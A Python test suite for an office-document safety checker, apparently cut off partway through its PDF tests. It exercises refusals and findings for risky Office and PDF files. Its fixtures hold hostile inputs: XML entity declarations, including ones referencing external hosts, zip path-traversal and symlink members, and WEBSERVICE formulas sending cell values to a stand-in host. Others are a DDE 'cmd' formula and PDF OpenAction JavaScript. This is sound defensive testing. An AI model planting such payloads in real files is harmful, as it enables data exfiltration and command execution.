"""Tests for the office-toolkit commands. Standard library only. All data is invented.

Run:  python3 -I -m unittest discover -s office-toolkit/tests -v
"""

import ast
import contextlib
import hashlib
import io
import json
import os
import random
import subprocess
import sys
import tempfile
import unittest
import warnings
import zipfile
from unittest import mock

HERE = os.path.dirname(os.path.abspath(__file__))
SCRIPTS = os.path.join(os.path.dirname(HERE), "scripts")
sys.path.insert(0, HERE)
sys.path.insert(0, SCRIPTS)

import office_builder as ob  # noqa: E402
import _ooxml  # noqa: E402
import office_check  # noqa: E402

SECRET = "Zorblax-Sample-7731"
DATE = "2026-01-02T00:00:00Z"
VBA_REL = "http://schemas.microsoft.com/office/2006/relationships/vbaProject"
MIB = 1024 * 1024
# A Word body whose one run is an entity the document type declares. If the entity
# ever expanded, SECRET would reach the parsed tree.
ENTITY_BODY = ("<w:document %s><w:body><w:p><w:r><w:t>&x;</w:t></w:r></w:p></w:body></w:document>"
               % ob.W_NS)
INTERNAL_ENTITY = '<!DOCTYPE w:document [<!ENTITY x "%s">]>' % SECRET
EXTERNAL_ENTITY = '<!DOCTYPE w:document [<!ENTITY x SYSTEM "https://entities.invalid/part.xml">]>'


def run(script, *args, cwd):
    p = subprocess.run([sys.executable, "-I", os.path.join(SCRIPTS, script), *args], cwd=cwd,
                       capture_output=True, text=True, timeout=180)
    return p.returncode, p.stdout, p.stderr


def sha(path):
    with open(path, "rb") as fh:
        return hashlib.sha256(fh.read()).hexdigest()


def codes(result):
    return {f["code"]: f for f in result["findings"]}


def ins(text, author="Ada Example", cid=10):
    return ('<w:ins w:id="%d" w:author="%s" w:date="%s"><w:r><w:t xml:space="preserve">%s</w:t></w:r></w:ins>'
            % (cid, author, DATE, text))


def dele(text, author="Ada Example", cid=11):
    return ('<w:del w:id="%d" w:author="%s" w:date="%s"><w:r><w:delText xml:space="preserve">%s</w:delText></w:r></w:del>'
            % (cid, author, DATE, text))


def run_text(text):
    return '<w:r><w:t xml:space="preserve">%s</w:t></w:r>' % text


class Base(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.dir = os.path.realpath(self.tmp.name)

    def tearDown(self):
        self.tmp.cleanup()

    def path(self, name):
        return os.path.join(self.dir, name)

    def check(self, path, *extra):
        code, out, err = run("office_check.py", os.path.basename(path), "--root", self.dir, "--json", *extra,
                             cwd=self.dir)
        self.assertEqual(err, "", err)
        return code, json.loads(out), out

    def text(self, path, *extra):
        return run("office_check.py", os.path.basename(path), "--root", self.dir, *extra, cwd=self.dir)

    def in_process(self, path):
        """office_check run in this process, so a test can shrink a limit with mock."""
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            code = office_check.main([path, "--root", self.dir, "--json"])
        return code, json.loads(out.getvalue())

    def assertNotChecked(self, path, reason):
        """Exit 2, the documented refusal, and the reason it names."""
        code, result = self.in_process(path)
        self.assertEqual(code, 2, result)
        self.assertEqual(result["exit"], 2)
        self.assertIn(reason, result.get("refused", ""))


class WordChecks(Base):
    def test_clean_document_exits_zero_and_carries_the_notice(self):
        path = ob.word(ob.para("Invented heading")).save(self.path("clean.docx"))
        before = sha(path)
        code, result, _ = self.check(path)
        self.assertEqual(code, 0, result)
        self.assertEqual(result["exit"], 0)
        self.assertEqual(result["kind"], "docx")
        self.assertIn("not an instruction", result["notice"])
        self.assertEqual([f for f in result["findings"] if f["severity"] != "info"], [])
        self.assertEqual(sha(path), before)

    def test_external_template_is_critical_and_its_target_stays_hidden(self):
        pkg = ob.add_settings(ob.word(ob.para("Body")), "https://templates.invalid/%s.dotm" % SECRET)
        path = pkg.save(self.path("template.docx"))
        code, result, out = self.check(path)
        self.assertEqual(code, 1)
        found = codes(result)["external-attachedTemplate"]
        self.assertEqual(found["severity"], "critical")
        self.assertIn("https address", found["note"])
        self.assertNotIn(SECRET, out)
        code, result, out = self.check(path, "--allow-values")
        self.assertIn(SECRET, out)

    def test_fields_hidden_text_changes_comments_and_macros_are_found(self):
        body = (
            '<w:p><w:fldSimple w:instr=\' INCLUDEPICTURE "https://images.invalid/a.png" \'>'
            '<w:r><w:t>x</w:t></w:r></w:fldSimple></w:p>'
            '<w:p><w:r><w:rPr><w:vanish/></w:rPr><w:t>%s</w:t></w:r></w:p>'
            '<w:p>%s</w:p>'
            '<w:p><w:fldSimple w:instr=" PAGE "><w:r><w:t>1</w:t></w:r></w:fldSimple></w:p>' % (SECRET, ins("added"))
        )
        pkg = ob.add_comments(ob.word(body, macro=True, with_core=True), [("0", "Bea Invented", SECRET)])
        pkg.part("word/vbaProject.bin", b"\x00invented macro bytes", "application/vnd.ms-office.vbaProject")
        pkg.rel("word/document.xml", VBA_REL, "vbaProject.bin")
        path = pkg.save(self.path("risky.docm"))
        code, result, out = self.check(path)
        self.assertEqual(code, 1)
        found = codes(result)
        self.assertEqual(found["macro-project"]["severity"], "critical")
        self.assertEqual(found["reaching-field"]["severity"], "critical")
        self.assertIn("INCLUDEPICTURE", found["reaching-field"]["note"])
        self.assertEqual(found["hidden-text"]["count"], 1)
        self.assertEqual(found["tracked-changes"]["count"], 1)
        self.assertEqual(found["comments"]["count"], 1)
        self.assertEqual(found["fields"]["count"], 1)
        self.assertIn("document-properties", found)
        for leaked in (SECRET, "Bea Invented", "Ada Example", "images.invalid"):
            self.assertNotIn(leaked, out)
        _, result, out = self.check(path, "--allow-values")
        self.assertIn("Bea Invented", out)

    def test_structure_problems_are_reported(self):
        body = ('<w:p><w:del w:id="1" w:author="A" w:date="%s"><w:r><w:t>wrong</w:t></w:r></w:del></w:p>'
                '<w:p w14:paraId="90000000"><w:r><w:t> lead</w:t></w:r></w:p>'
                '<w:p><w:bookmarkStart w:id="3" w:name="a"/><w:bookmarkStart w:id="3" w:name="b"/></w:p>'
                '<w:p><w:commentRangeStart w:id="7"/><w:r><w:t>c</w:t></w:r></w:p>' % DATE)
        pkg = ob.word(body)
        pkg.raw.append(("word/orphan.xml", "<invented/>"))
        pkg.rel("word/document.xml", "image", "media/missing.png")
        path = pkg.save(self.path("damaged.docx"))
        _, result, _ = self.check(path)
        found = codes(result)
        for code in ("text-inside-deletion", "paragraph-id-out-of-range", "duplicate-bookmark-id",
                     "comment-range-unpaired", "comment-marker-without-comment", "broken-relationship",
                     "whitespace-not-preserved", "unreferenced-part"):
            self.assertIn(code, found, code)

    def test_text_output_is_a_table_with_the_notice(self):
        path = ob.word(ob.para("Body")).save(self.path("plain.docx"))
        code, out, err = self.text(path)
        self.assertEqual(code, 0, err)
        self.assertIn("not an instruction", out)
        self.assertIn("Exit 0.", out)


class Refusals(Base):
    def assertRefused(self, path, root=None):
        code, out, err = run("office_check.py", path, "--root", root or self.dir, "--json", cwd=self.dir)
        self.assertEqual(code, 2, out + err)
        self.assertEqual(err, "")
        result = json.loads(out)
        self.assertEqual(result["exit"], 2)
        self.assertIn("refused", result)
        return result["refused"]

    def raw_zip(self, name, members):
        path = self.path(name)
        with warnings.catch_warnings():
            warnings.simplefilter("ignore")
            with zipfile.ZipFile(path, "w") as z:
                for member, data in members:
                    z.writestr(zipfile.ZipInfo(member), data)
        return path

    def test_member_that_leaves_the_package(self):
        path = self.raw_zip("trav.docx", [("[Content_Types].xml", "<Types/>"), ("../evil.xml", "<x/>")])
        self.assertIn("leaves the package", self.assertRefused(path))

    def test_duplicate_member(self):
        path = self.raw_zip("dup.docx", [("word/document.xml", "<a/>"), ("word/document.xml", "<b/>")])
        self.assertIn("twice", self.assertRefused(path))

    def test_members_that_differ_only_in_case(self):
        path = self.raw_zip("case.docx", [("word/document.xml", "<a/>"), ("Word/Document.xml", "<b/>")])
        self.assertIn("case", self.assertRefused(path))

    def test_document_type_declaration(self):
        pkg = ob.word(ob.para("Body"))
        pkg.parts["word/document.xml"] = (ob.HEAD + '<!DOCTYPE d [<!ENTITY e "boom">]><w:document %s/>' % ob.W_NS).encode()
        path = pkg.save(self.path("doctype.docx"))
        self.assertIn("document type", self.assertRefused(path))

    def test_not_a_zip(self):
        path = self.path("notzip.docx")
        with open(path, "w") as fh:
            fh.write("invented plain text")
        self.assertIn("not an Office package", self.assertRefused(path))

    def test_legacy_binary(self):
        path = self.path("legacy.doc")
        with open(path, "wb") as fh:
            fh.write(b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 64)
        self.assertIn("legacy", self.assertRefused(path))

    def test_symbolic_link(self):
        target = ob.word(ob.para("Body")).save(self.path("real.docx"))
        link = self.path("link.docx")
        os.symlink(target, link)
        self.assertIn("symbolic link", self.assertRefused(link))

    def test_file_outside_the_root(self):
        other = tempfile.TemporaryDirectory()
        self.addCleanup(other.cleanup)
        path = ob.word(ob.para("Body")).save(os.path.join(os.path.realpath(other.name), "away.docx"))
        self.assertIn("outside", self.assertRefused(path))

    def test_damaged_member_is_not_checked(self):
        pkg = ob.word(ob.para("Body"))
        path = self.path("crc.docx")
        with zipfile.ZipFile(path, "w", zipfile.ZIP_STORED) as z:
            z.writestr("_rels/.rels", ob.HEAD + '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
                       '<Relationship Id="rId1" Type="%sofficeDocument" Target="word/document.xml"/></Relationships>' % ob.REL)
            z.writestr("word/document.xml", pkg.parts["word/document.xml"])
        with open(path, "rb") as fh:
            data = fh.read()
        with open(path, "wb") as fh:
            fh.write(data.replace(b"Body", b"Bodz", 1))
        self.assertIn("not checked", self.assertRefused(path))

    def test_spreadsheet_formats_other_than_a_package_are_refused(self):
        path = self.raw_zip("odd.docx", [("[Content_Types].xml", "<Types/>"), ("content.xml", "<x/>")])
        self.assertIn("not a Word, Excel or PowerPoint", self.assertRefused(path))

    def test_symbolic_link_inside_the_zip(self):
        path = self.path("zlink.docx")
        info = zipfile.ZipInfo("word/document.xml")
        info.external_attr = 0o120777 << 16
        with zipfile.ZipFile(path, "w") as z:
            z.writestr(info, "../../invented-target")
        self.assertIn("symbolic link", self.assertRefused(path))


class DocumentTypeRefusals(Base):
    """A document type is refused by the parser in every encoding it reads, so no
    entity expands. Each case runs the real command and expects exit 2."""

    def refused(self, data, script="office_check.py"):
        pkg = ob.word(ob.para("Body"))
        pkg.parts["word/document.xml"] = data
        path = pkg.save(self.path("dtd.docx"))
        if script == "office_check.py":
            args = (os.path.basename(path),)
        else:
            ob.word(ob.para("Body")).save(self.path("plain.docx"))
            args = ("plain.docx", os.path.basename(path))
        code, out, err = run(script, *args, "--root", self.dir, "--json", cwd=self.dir)
        self.assertEqual(err, "")
        self.assertEqual(code, 2, out)
        result = json.loads(out)
        self.assertEqual(result["exit"], 2)
        self.assertIn("word/document.xml declares a document type; refused", result["refused"])
        self.assertNotIn(SECRET, out)
        return result

    def test_utf16_little_endian_without_a_byte_order_mark(self):
        data = (INTERNAL_ENTITY + ENTITY_BODY).encode("utf-16-le")
        self.assertNotIn(data[:2], (b"\xff\xfe", b"\xfe\xff"))
        self.refused(data)

    def test_utf16_big_endian_without_a_byte_order_mark(self):
        data = (INTERNAL_ENTITY + ENTITY_BODY).encode("utf-16-be")
        self.assertNotIn(data[:2], (b"\xff\xfe", b"\xfe\xff"))
        self.refused(data)

    def test_utf16_with_a_byte_order_mark(self):
        self.refused(b"\xff\xfe" + (INTERNAL_ENTITY + ENTITY_BODY).encode("utf-16-le"))
        self.refused(b"\xfe\xff" + (INTERNAL_ENTITY + ENTITY_BODY).encode("utf-16-be"))

    def test_latin1_declared_part(self):
        head = '<?xml version="1.0" encoding="ISO-8859-1"?>'
        self.refused((head + INTERNAL_ENTITY + ENTITY_BODY.replace("&x;", "café &x;")).encode("latin-1"))

    def test_utf8_internal_entity(self):
        self.refused((ob.HEAD + INTERNAL_ENTITY + ENTITY_BODY).encode("utf-8"))

    def test_external_entity_reference(self):
        self.refused((ob.HEAD + EXTERNAL_ENTITY + ENTITY_BODY).encode("utf-8"))

    def test_redline_check_refuses_too(self):
        self.refused((INTERNAL_ENTITY + ENTITY_BODY).encode("utf-16-le"), script="redline_check.py")

    def test_parser_refuses_before_any_entity_expands(self):
        variants = [
            (INTERNAL_ENTITY + ENTITY_BODY).encode("utf-16-le"),
            (INTERNAL_ENTITY + ENTITY_BODY).encode("utf-16-be"),
            (ob.HEAD + EXTERNAL_ENTITY + ENTITY_BODY).encode("utf-8"),
            b'<!DOCTYPE a [<!NOTATION n SYSTEM "invented">]><a/>',
            b'<!DOCTYPE a [<!ENTITY % p SYSTEM "https://entities.invalid/p.dtd"> %p;]><a/>',
        ]
        for data in variants:
            with self.assertRaises(_ooxml.Refusal):
                _ooxml.parse_xml(data, "part.xml")

    def test_utf16_part_without_a_document_type_is_read(self):
        body = ("<w:document %s><w:body><w:p><w:r><w:rPr><w:vanish/></w:rPr><w:t>%s</w:t></w:r></w:p>"
                "</w:body></w:document>" % (ob.W_NS, SECRET))
        for data in (body.encode("utf-16-le"), body.encode("utf-16-be"),
                     b"\xff\xfe" + ('<?xml version="1.0" encoding="UTF-16"?>' + body).encode("utf-16-le")):
            pkg = ob.word("")
            pkg.parts["word/document.xml"] = data
            path = pkg.save(self.path("utf16.docx"))
            code, result, out = self.check(path)
            self.assertEqual(code, 1, result)
            found = codes(result)
            self.assertEqual(found["hidden-text"]["count"], 1)
            self.assertNotIn("xml-not-well-formed", found)
            self.assertNotIn(SECRET, out)

    def test_the_words_in_a_comment_are_not_a_declaration(self):
        root = _ooxml.parse_xml(b"<a><!-- <!DOCTYPE x [<!ENTITY y 'z'>]> --><![CDATA[<!DOCTYPE>]]></a>", "part.xml")
        self.assertEqual(root.tag, "a")
        self.assertEqual(root.text, "<!DOCTYPE>")

    def test_not_well_formed_and_unknown_encodings_read_as_damage(self):
        self.assertIsNone(_ooxml.parse_xml(b"<a><b></a>", "part.xml"))
        self.assertIsNone(_ooxml.parse_xml(b'<?xml version="1.0" encoding="x-invented"?><a/>', "part.xml"))


class PackageLimits(Base):
    """Every limit SKILL.md names refuses the package with exit 2 and says which one.
    The large limits are shrunk with mock, so no test writes a large file."""

    def word(self, name, extra=()):
        pkg = ob.word(ob.para("Body"))
        for member, data in extra:
            pkg.part(member, data, "application/octet-stream")
        return pkg.save(self.path(name))

    def test_encrypted_member(self):
        path = self.word("enc.docx")
        ob.patch_zip(path, "word/document.xml", local={"flags": 0x1}, central={"flags": 0x1})
        self.assertNotChecked(path, "an encrypted member; not read")

    def test_encrypted_flag_in_the_local_header_only(self):
        path = self.word("enc-local.docx")
        ob.patch_zip(path, "word/document.xml", local={"flags": 0x1})
        self.assertNotChecked(path, "an encrypted member; not read")

    def test_member_count(self):
        path = self.word("count.docx")
        with mock.patch.object(_ooxml, "MAX_MEMBERS", 2):
            self.assertNotChecked(path, "more than 2 members in the package; refused")

    def test_size_of_one_part(self):
        path = self.word("part.docx", [("word/media/pad.bin", b"a" * (MIB + 1))])
        with mock.patch.object(_ooxml, "MAX_PART", MIB):
            self.assertNotChecked(path, "a member would unpack to more than 1 MiB; refused")

    def test_total_unpacked_size(self):
        noise = random.Random(7)
        path = self.word("total.docx", [("word/media/a.bin", noise.randbytes(600 * 1024)),
                                        ("word/media/b.bin", noise.randbytes(600 * 1024))])
        with mock.patch.object(_ooxml, "MAX_TOTAL", MIB):
            self.assertNotChecked(path, "the package would unpack to more than 1 MiB; refused")

    def test_compression_ratio(self):
        path = self.word("ratio.docx", [("word/media/zeros.bin", bytes(4 * MIB))])
        self.assertLess(os.path.getsize(path), 64 * 1024)
        self.assertNotChecked(path, "a member is compressed more than 400 to 1; refused")

    def test_file_size(self):
        noise = random.Random(11)
        path = self.word("big.docx", [("word/media/noise.bin", noise.randbytes(MIB + 4096))])
        with mock.patch.object(_ooxml, "MAX_FILE", MIB):
            self.assertNotChecked(path, "the file is larger than 1 MiB; refused")

    def test_encrypted_office_file_in_a_compound_file(self):
        path = self.path("protected.docx")
        with open(path, "wb") as fh:
            fh.write(b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 56 + "EncryptedPackage".encode("utf-16-le"))
        self.assertNotChecked(path, "a legacy binary or password-protected Office file; not read")

    def test_local_header_understates_the_size(self):
        path = self.word("local.docx")
        with zipfile.ZipFile(path) as z:
            size = z.getinfo("word/document.xml").file_size
        ob.patch_zip(path, "word/document.xml", local={"usize": size - 10})
        self.assertNotChecked(path, "the local and central headers of a member disagree; refused")

    def test_central_header_understates_the_size(self):
        path = self.word("central.docx")
        with zipfile.ZipFile(path) as z:
            size = z.getinfo("word/document.xml").file_size
        ob.patch_zip(path, "word/document.xml", central={"usize": size - 10})
        self.assertNotChecked(path, "the local and central headers of a member disagree; refused")

    def test_both_headers_understate_the_size(self):
        path = self.word("both.docx")
        with zipfile.ZipFile(path) as z:
            size = z.getinfo("word/document.xml").file_size
        ob.patch_zip(path, "word/document.xml", local={"usize": size - 10}, central={"usize": size - 10})
        self.assertNotChecked(path, "a member unpacks to more than its stated size; refused")

    def test_a_package_within_the_limits_is_read(self):
        code, result = self.in_process(self.word("fine.docx", [("word/media/pad.bin", b"invented")]))
        self.assertEqual(code, 0, result)

    def rewrite(self, source, name, zip64=False, stream=False):
        """The same members written again with zip64 local headers, or as a stream
        with data descriptors (sizes after the data), as other zip writers do."""
        with zipfile.ZipFile(source) as z:
            members = [(i.filename, z.read(i)) for i in z.infolist()]

        class Unseekable:
            def __init__(self, fh):
                self.fh = fh

            def write(self, data):
                return self.fh.write(data)

            def flush(self):
                self.fh.flush()

        path = self.path(name)
        with open(path, "wb") as raw:
            with zipfile.ZipFile(Unseekable(raw) if stream else raw, "w", zipfile.ZIP_DEFLATED) as z:
                for member, data in members:
                    with z.open(member, "w", force_zip64=zip64) as fh:
                        fh.write(data)
        return path

    def test_zip64_local_headers_are_read(self):
        path = self.rewrite(self.word("plain64.docx"), "zip64.docx", zip64=True)
        with open(path, "rb") as fh:
            self.assertEqual(fh.read(30)[22:26], b"\xff\xff\xff\xff")
        code, result = self.in_process(path)
        self.assertEqual(code, 0, result)

    def test_data_descriptors_are_read(self):
        path = self.rewrite(self.word("plain-dd.docx"), "stream.docx", stream=True)
        with zipfile.ZipFile(path) as z:
            self.assertTrue(all(i.flag_bits & 0x8 for i in z.infolist()))
        code, result = self.in_process(path)
        self.assertEqual(code, 0, result)


class ExcelChecks(Base):
    def test_calling_functions_in_cells_names_and_rules(self):
        cf = ('<conditionalFormatting sqref="A1"><cfRule type="expression" priority="1">'
              '<formula>WEBSERVICE("https://q.invalid")&lt;&gt;""</formula></cfRule></conditionalFormatting>'
              '<dataValidations count="1"><dataValidation type="custom" sqref="B1">'
              '<formula1>LEN(_xlfn.WEBSERVICE("https://q.invalid"))&gt;0</formula1></dataValidation></dataValidations>')
        rows = '<row r="1">%s%s</row>' % (ob.cell("A1", "0", 'WEBSERVICE("https://q.invalid/?id="&amp;B1)'),
                                          ob.cell("B1", "7"))
        names = '<definedName name="Pull">_xlfn.WEBSERVICE("https://q.invalid")</definedName>'
        path = ob.workbook([(SECRET, rows, None)], names, {1: cf}).save(self.path("calls.xlsx"))
        code, result, out = self.check(path)
        self.assertEqual(code, 1)
        hits = [f for f in result["findings"] if f["code"] == "formula-webservice"]
        self.assertEqual({f["severity"] for f in hits}, {"critical"})
        notes = " ".join(f["note"] for f in hits)
        self.assertIn("cell formulas at A1", notes)
        self.assertIn("defined names", notes)
        self.assertIn("conditional format or data validation rules", notes)
        rule_hit = [f for f in hits if "rules" in f["note"]][0]
        self.assertEqual(rule_hit["count"], 2)
        self.assertNotIn(SECRET, out)
        self.assertNotIn("q.invalid", out)
        self.assertIn("sheet 1", out)

    def test_dynamic_data_exchange_and_strings_are_told_apart(self):
        rows = '<row r="1">%s%s</row>' % (ob.cell("A1", "0", "cmd|' /C invented'!A0"),
                                          ob.cell("A2", "0", '"a|b"&amp;"WEBSERVICE("'))
        path = ob.workbook([("S", rows, None)]).save(self.path("dde.xlsx"))
        _, result, _ = self.check(path)
        found = codes(result)
        self.assertEqual(found["formula-dynamic-data-exchange"]["severity"], "critical")
        self.assertEqual(found["formula-dynamic-data-exchange"]["count"], 1)
        self.assertNotIn("formula-webservice", found)

    def test_very_hidden_sheet_cached_error_and_uncalculated_formula(self):
        rows = '<row r="1">%s%s</row>' % ('<c r="A1" t="e"><f>B1/0</f><v>#REF!</v></c>', ob.cell("C1", None, "1+1"))
        path = ob.workbook([("Shown", "", None), ("Kept", rows, "veryHidden")]).save(self.path("hidden.xlsx"))
        _, result, _ = self.check(path)
        found = codes(result)
        self.assertEqual(found["hidden-sheet"]["where"], "sheet 2")
        self.assertIn("veryHidden", found["hidden-sheet"]["note"])
        self.assertIn("#REF! at A1", found["error-cells"]["note"])
        self.assertEqual(found["formula-not-calculated"]["count"], 1)

    def test_links_to_other_workbooks(self):
        pkg = ob.workbook([("S", "", None)])
        pkg.part("xl/externalLinks/externalLink1.xml",
                 ob.HEAD + '<externalLink %s><externalBook r:id="rId1"/></externalLink>' % ob.S_NS,
                 "application/vnd.openxmlformats-officedocument.spreadsheetml.externalLink+xml")
        pkg.rel("xl/workbook.xml", "externalLink", "externalLinks/externalLink1.xml")
        pkg.rel("xl/externalLinks/externalLink1.xml", "externalLinkPath",
                "file:///C:/invented/%s.xlsx" % SECRET, external=True)
        path = pkg.save(self.path("links.xlsx"))
        _, result, out = self.check(path)
        found = codes(result)
        self.assertIn("external-workbook-links", found)
        self.assertEqual(found["external-externalLinkPath"]["severity"], "critical")
        self.assertNotIn(SECRET, out)

    def test_formula_listing(self):
        rows = '<row r="1">%s%s</row>' % (ob.cell("A1", "2", "1+1"), ob.cell("B1", "4", "A1*2"))
        path = ob.workbook([("S", rows, None)]).save(self.path("list.xlsx"))
        _, result, _ = self.check(path, "--formulas")
        self.assertEqual(codes(result)["formula-cells"]["count"], 2)
        self.assertEqual(result["formula_cells"], ["sheet 1 A1", "sheet 1 B1"])
        _, result, _ = self.check(path, "--formulas", "--allow-values")
        self.assertIn("sheet 1 (S) B1: A1*2", result["formula_cells"])

    def test_findings_are_capped(self):
        rows = "".join('<row r="%d">%s</row>' % (i, '<c r="A%d" t="e"><v>#N/A</v></c>' % i) for i in range(1, 4))
        sheets = [("S%d" % i, rows, "hidden") for i in range(1, 8)]
        path = ob.workbook(sheets).save(self.path("many.xlsx"))
        _, result, _ = self.check(path, "--max-findings", "3")
        self.assertEqual(len(result["findings"]), 3)
        self.assertGreater(result["dropped"], 0)


class PowerPointChecks(Base):
    def test_hidden_slide_notes_off_slide_small_font_and_placeholder(self):
        first = ob.shape(2, 0, 0, 1000000, 1000000, "Invented title")
        second = (ob.shape(2, 8800000, 0, 1000000, 1000000, "Lorem ipsum filler")
                  + ob.shape(3, 0, 0, 1000000, 1000000, "Tiny", size=800))
        path = ob.deck([(first, False), (second, True)], notes_for=(1,)).save(self.path("deck.pptx"))
        code, result, _ = self.check(path)
        self.assertEqual(code, 1)
        found = codes(result)
        self.assertEqual(found["hidden-slides"]["where"], "slides 2")
        self.assertEqual(found["speaker-notes"]["where"], "slides 1")
        self.assertEqual(found["off-slide-shape"]["where"], "slides 2")
        self.assertEqual(found["small-font"]["where"], "slides 2")
        self.assertEqual(found["placeholder-text"]["where"], "slides 2")
        self.assertNotIn("duplicate-shape-id", found)

    def test_clean_deck(self):
        path = ob.deck([(ob.shape(2, 0, 0, 1000000, 1000000), False)]).save(self.path("clean.pptx"))
        code, result, _ = self.check(path)
        self.assertEqual(code, 0, result)


class Redline(Base):
    def doc(self, name, body, comments=None):
        pkg = ob.word(body)
        if comments:
            ob.add_comments(pkg, comments)
        return pkg.save(self.path(name))

    def compare(self, original, edited, *extra):
        code, out, err = run("redline_check.py", os.path.basename(original), os.path.basename(edited),
                             "--root", self.dir, "--json", *extra, cwd=self.dir)
        self.assertEqual(err, "", err)
        return code, json.loads(out), out

    def original(self):
        return self.doc("a.docx", "<w:p>%s%s%s</w:p>" % (run_text("Stored at "), run_text(SECRET), run_text(" degrees.")))

    def test_every_edit_tracked(self):
        a = self.original()
        b = self.doc("b.docx", "<w:p>%s%s%s%s</w:p>" % (run_text("Stored at "), dele(SECRET, cid=1),
                                                         ins("five", cid=2), run_text(" degrees.")))
        before = (sha(a), sha(b))
        code, result, _ = self.compare(a, b)
        self.assertEqual(code, 0, result)
        self.assertEqual(codes(result)["new-tracked-changes"]["count"], 2)
        self.assertEqual((sha(a), sha(b)), before)

    def test_untracked_edit_is_found_without_showing_text(self):
        a = self.original()
        b = self.doc("b.docx", "<w:p>%s%s%s</w:p>" % (run_text("Stored at "), run_text("five"), run_text(" degrees.")))
        code, result, out = self.compare(a, b)
        self.assertEqual(code, 1)
        self.assertIn("paragraphs: original 1, edited 1", codes(result)["untracked-edit"]["note"])
        self.assertNotIn(SECRET, out)
        self.assertNotIn("five", out)
        _, result, out = self.compare(a, b, "--allow-values")
        self.assertIn("[-%s -]{+five +}" % SECRET, codes(result)["untracked-edit"]["values"][0])

    def test_author_must_match(self):
        a = self.original()
        b = self.doc("b.docx", "<w:p>%s%s%s%s</w:p>" % (run_text("Stored at "), dele(SECRET, cid=1),
                                                         ins("five", cid=2), run_text(" degrees.")))
        code, result, _ = self.compare(a, b, "--author", "Bea Invented")
        self.assertEqual(code, 1)
        self.assertEqual(codes(result)["change-by-another-author"]["count"], 2)

    def test_change_without_author(self):
        a = self.original()
        b = self.doc("b.docx", '<w:p>%s<w:ins w:id="4"><w:r><w:t>new</w:t></w:r></w:ins>%s%s</w:p>'
                     % (run_text("Stored at "), run_text(SECRET), run_text(" degrees.")))
        code, result, _ = self.compare(a, b)
        self.assertEqual(code, 1)
        self.assertEqual(codes(result)["change-without-author"]["count"], 1)

    def test_rewritten_change_of_the_original_counts(self):
        a = self.doc("a.docx", "<w:p>%s%s</w:p>" % (run_text("Kept "), ins("alpha", cid=1)))
        b = self.doc("b.docx", "<w:p>%s%s</w:p>" % (run_text("Kept "), ins("omega", cid=1)))
        code, result, _ = self.compare(a, b)
        self.assertEqual(code, 1)
        self.assertIn("untracked-edit", codes(result))

    def test_page_number_field_is_compared_by_name(self):
        page = '<w:p><w:fldSimple w:instr=" PAGE "><w:r><w:t>%d</w:t></w:r></w:fldSimple></w:p>'
        a = self.doc("a.docx", ob.para("Body") + page % 3)
        b = self.doc("b.docx", ob.para("Body") + page % 4)
        code, result, _ = self.compare(a, b)
        self.assertEqual(code, 0, result)

    def test_field_and_hidden_text_changes(self):
        a = self.doc("a.docx", '<w:p><w:fldSimple w:instr=" DATE "><w:r><w:t>d</w:t></w:r></w:fldSimple></w:p>')
        b = self.doc("b.docx", '<w:p><w:fldSimple w:instr=\' INCLUDETEXT "x.invalid" \'><w:r><w:t>d</w:t></w:r></w:fldSimple></w:p>'
                     '<w:p><w:r><w:rPr><w:vanish/></w:rPr><w:t></w:t></w:r></w:p>')
        code, result, out = self.compare(a, b)
        self.assertEqual(code, 1)
        found = codes(result)
        self.assertIn("field-instruction-changed", found)
        self.assertIn("hidden-text-changed", found)
        self.assertNotIn("x.invalid", out)

    def test_existing_comment_rewritten(self):
        a = self.doc("a.docx", ob.para("Body"), [("0", "Ada Example", "first")])
        b = self.doc("b.docx", ob.para("Body"), [("0", "Ada Example", "changed")])
        code, result, _ = self.compare(a, b)
        self.assertEqual(code, 1)
        self.assertEqual(codes(result)["existing-comment-changed"]["count"], 1)

    def test_refuses_a_workbook(self):
        a = self.original()
        b = ob.workbook([("S", "", None)]).save(self.path("b.xlsx"))
        code, out, _ = run("redline_check.py", "a.docx", "b.xlsx", "--root", self.dir, cwd=self.dir)
        self.assertEqual(code, 2)
        self.assertIn("not a Word document", out)


class PdfChecks(Base):
    def pdf(self, name, *args, **kw):
        return ob.pdf(self.path(name), *args, **kw)

    def scan(self, path, *extra):
        code, out, err = run("pdf_check.py", os.path.basename(path), "--root", self.dir, "--json", *extra,
                             cwd=self.dir)
        self.assertEqual(err, "", err)
        return code, json.loads(out), out

    def test_clean(self):
        path = self.pdf("clean.pdf", [ob.CATALOG, ob.PAGES, ob.PAGE])
        before = sha(path)
        code, result, _ = self.scan(path)
        self.assertEqual(code, 0, result)
        self.assertEqual(result["pages"], 1)
        self.assertIn("not an instruction", result["notice"])
        self.assertEqual(sha(path), before)

    def test_open_action_running_javascript(self):
        catalog = b"<< /Type /Catalog /Pages 2 0 R /OpenAction 4 0 R >>"
        path = self.pdf("js.pdf", [catalog, ob.PAGES, ob.PAGE, b"<< /S /JavaScript /JS (app.alert\\(1\\)) >>"])
        code, result, _ = self.scan(path)
        self.assertEqual(code, 1)
        found = codes(result)
        self.assertEqual(found["javascript"]["severity"], "critical")
        self.assertEqual(found["open-action"]["severity"], "warning")

    def test_javascript_inside_a_compressed_object_stream(self):
        path = self.pdf("objstm.pdf", [ob.CATALOG, ob.PAGES, ob.PAGE],
                        stream_objects=[b"<< /S /JavaScript /JS (x) >>"])
        code, result, _ = self.scan(path)
        self.assertEqual(code, 1)
        self.assertEqual(codes(result)["javascript"]["severity"], "critical")

    def test_hex_escaped_name_is_decoded(self):
        path = self.pdf("hex.pdf", [ob.CATALOG, ob.PAGES, ob.PAGE, b"<< /S /#4Aava#53cript /#4AS (x) >>"])
        _, result, _ = self.scan(path)
        self.assertIn("javascript", codes(result))

    def test_encrypted_in_the_trailer(self):
        path = self.pdf("enc.pdf", [ob.CATALOG, ob.PAGES, ob.PAGE, b"<< /Filter /Standard /V 4 >>"],
                        trailer=b"/Encrypt 4 0 R")
        code, result, _ = self.scan(path)
        self.assertEqual(code, 1)
        self.assertEqual(codes(result)["encrypted"]["severity"], "warning")

    def test_incremental_update(self):
        path = self.pdf("upd.pdf", [ob.CATALOG, ob.PAGES, ob.PAGE], updates=1)
        code, result, _ = self.scan(path)
        self.assertEqual(code, 0)
        self.assertEqual(codes(result)["incremental-updates"]["count"], 1)

    def test_forms_redaction_fonts_and_information(self):
